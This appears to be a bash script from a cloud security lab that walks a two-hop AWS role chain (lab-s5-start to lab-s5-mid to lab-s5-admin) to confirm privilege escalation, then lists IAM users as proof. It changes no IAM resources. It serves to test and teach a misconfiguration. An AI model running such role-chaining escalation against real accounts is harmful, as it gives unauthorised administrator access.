#!/usr/bin/env bash
# S5 attack: walk a two-hop role chain, lab-s5-start -> lab-s5-mid -> lab-s5-admin.
# See scenarios/GROUND_TRUTH.md. UNLIKE every other attack script here, this one makes NO
# changes to IAM: the chain already works as Terraform built it, so there is nothing to revert.
set -euo pipefail

region=${AWS_REGION:-us-east-1}
account_id=$(aws sts get-caller-identity --query Account --output text)
start_arn="arn:aws:iam::${account_id}:role/lab-s5-start"
mid_arn="arn:aws:iam::${account_id}:role/lab-s5-mid"
admin_arn="arn:aws:iam::${account_id}:role/lab-s5-admin"

echo "Account: $account_id"
echo "Chain:   lab-s5-start -> lab-s5-mid -> lab-s5-admin"
echo "(read-only: this script changes nothing in IAM)"
echo

echo "== Step 1: assume lab-s5-start =="
creds=$(aws sts assume-role --role-arn "$start_arn" --role-session-name s5-start \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
read -r ak sk st <<<"$creds"
export AWS_ACCESS_KEY_ID=$ak AWS_SECRET_ACCESS_KEY=$sk AWS_SESSION_TOKEN=$st
echo "ok: assumed lab-s5-start"

echo "== Step 2: confirm lab-s5-start CANNOT directly assume lab-s5-admin =="
if aws sts assume-role --role-arn "$admin_arn" --role-session-name direct-check >/dev/null 2>&1; then
  echo "WARNING: lab-s5-start can assume lab-s5-admin directly. The two-hop chain is not actually required; investigate."
else
  echo "ok: denied directly, as expected -- the chain is required"
fi

echo "== Step 3: hop 1, assume lab-s5-mid FROM lab-s5-start's session =="
mid_creds=$(aws sts assume-role --role-arn "$mid_arn" --role-session-name s5-mid \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
read -r mak msk mst <<<"$mid_creds"
export AWS_ACCESS_KEY_ID=$mak AWS_SECRET_ACCESS_KEY=$msk AWS_SESSION_TOKEN=$mst
echo "ok: assumed lab-s5-mid"

echo "== Step 4: hop 2, assume lab-s5-admin FROM lab-s5-mid's session =="
admin_creds=$(aws sts assume-role --role-arn "$admin_arn" --role-session-name s5-admin \
  --query 'Credentials.[AccessKeyId,SecretAccessKey,SessionToken]' --output text)
read -r aak ask ast <<<"$admin_creds"
export AWS_ACCESS_KEY_ID=$aak AWS_SECRET_ACCESS_KEY=$ask AWS_SESSION_TOKEN=$ast
echo "ok: assumed lab-s5-admin"

echo "== Step 5: prove full escalation: list IAM users AS lab-s5-admin =="
aws iam list-users --region "$region" --query 'Users[].UserName' --output text
echo "ESCALATION CONFIRMED: the two-hop chain reaches administrator."

unset AWS_ACCESS_KEY_ID AWS_SECRET_ACCESS_KEY AWS_SESSION_TOKEN
echo
echo "== Done. Nothing to revert: no IAM resources were changed. =="
